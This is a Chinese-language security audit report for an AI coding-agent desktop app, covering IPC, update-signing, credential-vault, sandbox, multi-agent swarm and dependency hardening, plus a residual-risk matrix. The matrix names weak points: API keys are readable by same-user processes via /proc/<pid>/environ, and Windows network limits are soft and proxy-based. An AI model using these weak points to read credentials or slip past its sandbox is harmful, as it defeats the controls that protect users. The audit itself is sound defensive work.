| **M13-5** | **IPC 调用方来源帧强校验** | [`desktop/src/main/security-hardening.ts:225-242`](../desktop/src/main/security-hardening.ts#L225-L242)（`assertTrustedIpcSender`）与 [`desktop/src/main/index.ts:156-203`](../desktop/src/main/index.ts#L156-L203)（`registerIpcHandlers`） | 所有 `equaxis:*` IPC 通道统一经 `handleTrusted` 包装校验 `event.senderFrame.url` 归属及主窗口 `webContents` / `mainFrame` 身份，阻断跨源/子帧调用特权文件或 Shell 接口。 |
| **M13-6** | **自动更新包签名与发布者身份验签** | [`desktop/src/main/updater-signature.ts:172-375`](../desktop/src/main/updater-signature.ts#L172-L375)（`verifySha256SumsSignature`、`verifyInstallerCodeSignature`）、[`desktop/src/main/auto-updater.ts:49`](../desktop/src/main/auto-updater.ts#L49)（`ERR_SIGNATURE_MISMATCH`）与 [`desktop/src/main/updater-installer.ts:255-280`](../desktop/src/main/updater-installer.ts#L255-L280) | 支持 `SHA256SUMS` 离线 Ed25519 / Minisign（`Ed`/`ED` + KeyID + `trusted comment`）验签，及安装前 Windows Authenticode（Subject/Thumbprint）与 macOS `codesign` TeamID 核验。**边界声明**：因当前尚未配置商业签名与 Apple 公证 Secret，默认策略 `requireCodeSignature` 保持按需启用而非无条件阻断。 |
| **M13-7** | **API 凭据密文保管库、Windows ACL 与泄露自检** | [`desktop/src/main/credential-vault.ts:57-225`](../desktop/src/main/credential-vault.ts#L57-L225)、[`desktop/src/main/model-config-service.ts`](../desktop/src/main/model-config-service.ts)、[`desktop/src/main/agent-bridge/runtime-coordinator.ts:60-64`](../desktop/src/main/agent-bridge/runtime-coordinator.ts#L60-L64)、[`src/hub-daemon/security-utils.mjs:332-362`](../src/hub-daemon/security-utils.mjs#L332-L362)、[`src/hub-daemon/state-storage.mjs:74-121`](../src/hub-daemon/state-storage.mjs#L74-L121) 与 [`src/runtime-doctor.mjs:240-278`](../src/runtime-doctor.mjs#L240-L278) | Desktop 通过 Electron `safeStorage`（DPAPI / Keychain / libsecret）将 API Key 以 `storage: "equaxis-safe-storage"` + `${EQUAXIS_VAULT_KEY_*}` 占位符落盘（完全兼容 Pi `ReadOnlyAuthStorage.load()`），仅在子进程内存 `buildBackendEnv` 解密注入；Windows 下写 `auth.json` 与 `hub.token` 追加 `icacls /inheritance:r /grant:r <user>:(F)`；`equaxis doctor` 新增 `project-auth-leak` 检测仓库 `.pi/auth.json` / `.equaxis/credentials/openai.key`。 |
| **M13-8** | **默认安全策略基线全面收敛** | [`src/config/defaults.mjs:76,214-230`](../src/config/defaults.mjs#L76)、[`src/config/validate.mjs:464-468`](../src/config/validate.mjs#L464-L468)、[`packages/protocol/prompt-injection.mjs:665-669`](../packages/protocol/prompt-injection.mjs#L665-L669)、[`.pi/extensions/sandbox.ts:113,247-249`](../.pi/extensions/sandbox.ts#L113)、[`.pi/extensions/subagent-engine.ts:148`](../.pi/extensions/subagent-engine.ts#L148) 与 [`src/subagent-executor.mjs:207`](../src/subagent-executor.mjs#L207) | `promptInjection` 默认切换为 `{ enabled: true, mode: "block", minSeverity: "high" }`；`sandbox.fallbackAllowed` 默认改为 `false`（沙箱失败 Fail-Closed，显式开启降级时状态栏标注 `degraded`）；通用沙箱 `allowedHosts` 移除 `raw.githubusercontent.com`。 |

### 2. Equaxis Swarm 多智能体协同控制面审计（PR #121 / #130）

- **控制面网络与鉴权继承（[`src/hub-daemon/swarm-routes.mjs`](../src/hub-daemon/swarm-routes.mjs)）**：Swarm 控制接口（`SWARM_GET_ROUTES:5-12`、`SWARM_POST_ROUTES:14-24`）独占挂载于本地 Hub Daemon HTTP 控制面，完整继承 `127.0.0.1` 绑定、`Host`/`Origin`/`Sec-Fetch-Site` DNS Rebinding 与 CSRF 拦截及 `hub.token` + `timingSafeEqual` 请求头认证；`parseOptionalInt` / `parseOptionalSeqs`（`L47-68`）拒绝非整数与越界游标；`classifySwarmError`（`L28-45`）将跨权操作（403）与状态冲突（400/409）清晰隔离而不泄露内部堆栈。
- **Worker 权限边界、嵌套深度与成本熔断（[`src/swarm/swarm-manager.mjs`](../src/swarm/swarm-manager.mjs)）**：
  - `add`（`L222-272`）与 `killWorker`（`L394-413`）实施基于 `callerAgent` 的主体隔离：仅 `coordinator` 可更新全局标题/计划（`L423-426`），Worker 仅能管理和销毁自身派生的 Helper（`L367,400`），且受 `maxDepth` 与 `maxWorkers` 硬上界约束（`L237-244`）。
  - Worker 权限模式通过 `inheritedMode = params.permissionMode ?? parentMember.permissionMode ?? "default"`（`L266`）传递并受沙箱策略护栏约束；`buildWorkerEnv`（`L81-90`）仅传递 `EQUAXIS_SWARM_*` / `EQUAXIS_HUB_STATE_DIR` 控制标识而非注入宿主额外私钥；`enforceCostBrake`（`L119-136`）在累计开销超限时强制中止所有活跃 Worker 并拒绝对话唤醒（`L147-149`）。
- **隔离 Git Worktree Fail-Closed 与收尾防丢代码门禁（[`src/swarm/worktree-ops.mjs`](../src/swarm/worktree-ops.mjs)）**：
  - `createSwarmWorktree`（`L41-72`）对非 Git 仓库或分支命名非法（`validateGitBranchName`）执行 Fail-Closed 抛出异常，绝不悄悄退回 Coordinator 共享目录让写者互相踩踏；
  - `mergeSwarmWorktree`（`L181-209`）透传 `git merge-tree` 无工作区副作用预检与可选 `beforeMerge` 门禁；`assertMemberKillableWorktree`（`L238-255`）调用 `guardWorktreeBeforeKill`（`L78-98`），若 Worktree 存在未提交改动或未合入基线提交且非强制清理，返回 HTTP `409 EDIRTYWORKTREE` 拒绝销毁；全部 `git` 子进程均强制配置 `windowsHide: true`。
- **扩展状态协议隔离（[`.pi/extensions/swarm.ts`](../.pi/extensions/swarm.ts)）**：扩展端（`L59`）仅经 `#protocol/workspace-events`（`L4,81-100`）向宿主发送结构化 `swarm.update` 与 `swarm.board_message` 事件，`taskSummary` 截断为 256 字符以限制状态信道膨胀。

### 3. Task Todos 任务图持久化与并发防篡改审计

- **路径防穿越与原子持久化（[`src/task-store.mjs`](../src/task-store.mjs)）**：`assertSafeSessionId`（`L27-40`）拒绝空串、路径分隔符、`..`、驱动器前缀与 UNC 路径，并配合 `taskGraphPath`（`L49-54`）连续两次调用 `assertPathInsideBase` 锁定落盘目标在 `<projectRoot>/.pi/runtime/tasks/<sessionId>.json`；`saveTaskGraph`（`L61-72`）使用同目录随机 `.tmp` 临时文件与原子 `renameSync`（catch 块清理残留 `.tmp` 绝不阻断异常处理）。
- **结构化状态机、DAG 防环与密钥脱敏（[`src/task-store.mjs:147-232`](../src/task-store.mjs#L147-L232)）**：`reconcileAndValidateTaskGraph` 对 `id` / `title` / `owner` / `evidence` / `objective` / `focus` 统一经过 `redactWorkspaceText` 清理敏感模式与控制字符；调用 `detectBlockedByCycle`（`L98`）执行三色 DFS 环检测阻断死锁依赖，校验未知前置引用，强制单一 `owner` 同时最多仅允许一条 `in_progress` 任务，并通过 `createTaskStore` 的 `expectedRevision` 乐观并发检查（`L330-335`）防范多并发覆盖丢失状态。
- **扩展交互边界（[`.pi/extensions/task-todos.ts:77-156`](../.pi/extensions/task-todos.ts#L77-L156)）**：复诵仅通过 `before_agent_start` 消息尾注下发而非动态拼改 `systemPrompt`，保留 LLM 前缀提示词缓存与指令边界稳定性。

### 4. Pi `1.8.0` 运行时接入与全仓供应链 CVE 清零（`M13-9` ~ `M13-11`）

- **Pi `1.8.0` 严格版本锁定**：`scripts/check-pi-versions.mjs --strict-lockfile` 验证 `@earendil-works/pi-coding-agent`、`@earendil-works/pi-ai`、`@earendil-works/pi-tui` 精确锁定 `1.8.0` 且无范围内漂移；`ELECTRON_RUN_AS_NODE=1` 拉起 `scripts/equaxis.mjs --doctor --json` 在新版本 Electron 运行时下验证退出码 `0`（14 项检查通过）。
- **根目录与桌面端高危漏洞清零（`M13-9` / `M13-10`）**：
  - 根仓 [`package.json`](../package.json)：升级 `effect` 至 `^3.22.6`（修复 Fiber 并发 `AsyncLocalStorage` 上下文污染与 `TemplateLiteral` ReDoS）、升级 `firecrawl` 至 `^4.58.0`（收敛 `zod` 至 `4.6.7`）、新增 `overrides.follow-redirects >=1.16.3`（阻断跨域重定向敏感头部泄漏）；**`npm audit --audit-level=high` 返回 0 高危/严重漏洞**（仅存 `@earendil-works/pi-coding-agent` 间接传递的 2 项 low 级别 `minimatch` 通报，未动三包 `1.8.0` 精确锁定）。
  - 桌面端 [`desktop/package.json`](../desktop/package.json)：`electron` 从 EOL `^37.6.0` 升级至受支持稳定版 **`^45.6.1`**、`electron-builder` 升级至 `^26.18.1`、新增 `overrides.tar@^8.1.3`（修复路径穿越与归档帧解析高危漏洞），同步消除旧版 `electron` 诸多 Chromium/IPC UAF 与旧版 `extract-zip` 漏洞，并适配 `index.ts:1146` 中 Electron 45 已移除的 `LoginItemSettings.wasOpenedAsHidden` 属性；**`npm --prefix desktop audit --audit-level=high` 返回 0 高危/严重漏洞**。
- **GitHub 仓库安全基线与 Dependabot（`M13-11`）**：已通过 API 为 `6Riemann9/equaxis-agent` 全量开启 Private Vulnerability Reporting（PVR）、Dependabot Alerts & Security Updates、Secret Scanning 及 Secret Scanning Push Protection，并落盘 [`.github/dependabot.yml`](../.github/dependabot.yml) 覆盖根 `npm`、`/desktop` `npm`、`/crates/equaxis-native` `cargo` 与 `/` `github-actions` 四生态每周安全巡检。

### 5. v1.6 诚实残余风险矩阵与长期跟踪边界

| 分级 | 残余边界描述 | 受影响组件与现状 | 缓解与后续收敛条件 |
|---|---|---|---|
| **中** | **商业代码签名 / Apple 公证 Secret 与客户端默认强制验签未激活** | `release.yml` 与 `updater-signature.ts` / `updater-installer.ts` 验签流水线已完备，但仓库暂未配置商业证书与 Apple 公证凭据（`WIN_CSC_LINK` / `APPLE_API_KEY` 等），故默认 `signaturePolicy.requireCodeSignature` 未设为全局强制阻断。 | 取得签名证书与固定发布者 Ed25519 公钥并注入 Secrets 后，开启强制阻断并将内置公钥硬编码写入发布构建配置。 |
| **中** | **CLI 旧项目级 `.pi/auth.json` 兼容探针与纯 Node 模式未加密读回** | Desktop 已对新写入 `~/.pi/agent/auth.json` 默认启用 `safeStorage` 密文落盘，但 [`src/cli-subcommands.mjs:503-520`](../src/cli-subcommands.mjs#L503-L520) 出于兼容仍在检测链路中扫描项目 `.pi/auth.json`；且在非 Electron 纯 Node CLI 下若未运行由桌面注入环境变量的进程，Vault 密文条目无法自行调用 OS Keychain 解密。 | 运行 `equaxis --doctor` 会通过 `project-auth-leak` 报错阻断警示项目内明文凭据；后续大版本计划将项目内 `.pi/auth.json` 兼容完全废弃，并评估原生 Rust keyring CLI 解密通道。 |
| **中** | **同机同权限非特权环境进程边界与 Windows `proxy-env` 外联约束** | 与 v1.4 边界一致：未管理员提权的 Windows 桌面端 `allowlist` 网络模式仍基于代理环境变量软约束；且对解密注入到子进程 `env` 的 Vault API Key，同操作系统用户权限下的调试/读 `/proc/<pid>/environ` 等同级进程仍处于 OS 单用户信任域内。 | 不可信仓库与自动化任务坚持使用默认启用的 `os-sandbox` / `network="none"` / `container`，配合 M13-1 工作区信任门禁前置拦截未经确认的扩展/Hooks。 |
| **低** | **构建工具与传递链路中的中低危仅开发期依赖通报** | 根仓存在 `@earendil-works/pi-coding-agent` 间接依赖的 2 项 low 级别 `minimatch` 通报；桌面端存在构建/打包开发依赖 `electron-builder` -> `app-builder-lib` / `@electron/asar` 传递的 11 项 moderate `glob` / `minimatch` 通报（均不随运行态应用打包入客户端执行路径，且强行降级 `electron-builder@25` 会导致破坏性回归）。 | 已启用 Dependabot 每周自动跟踪上游 `electron-builder` 及 `@earendil-works/pi-*` 更新，待上游发版清除中低危传递依赖后平滑合并。 |
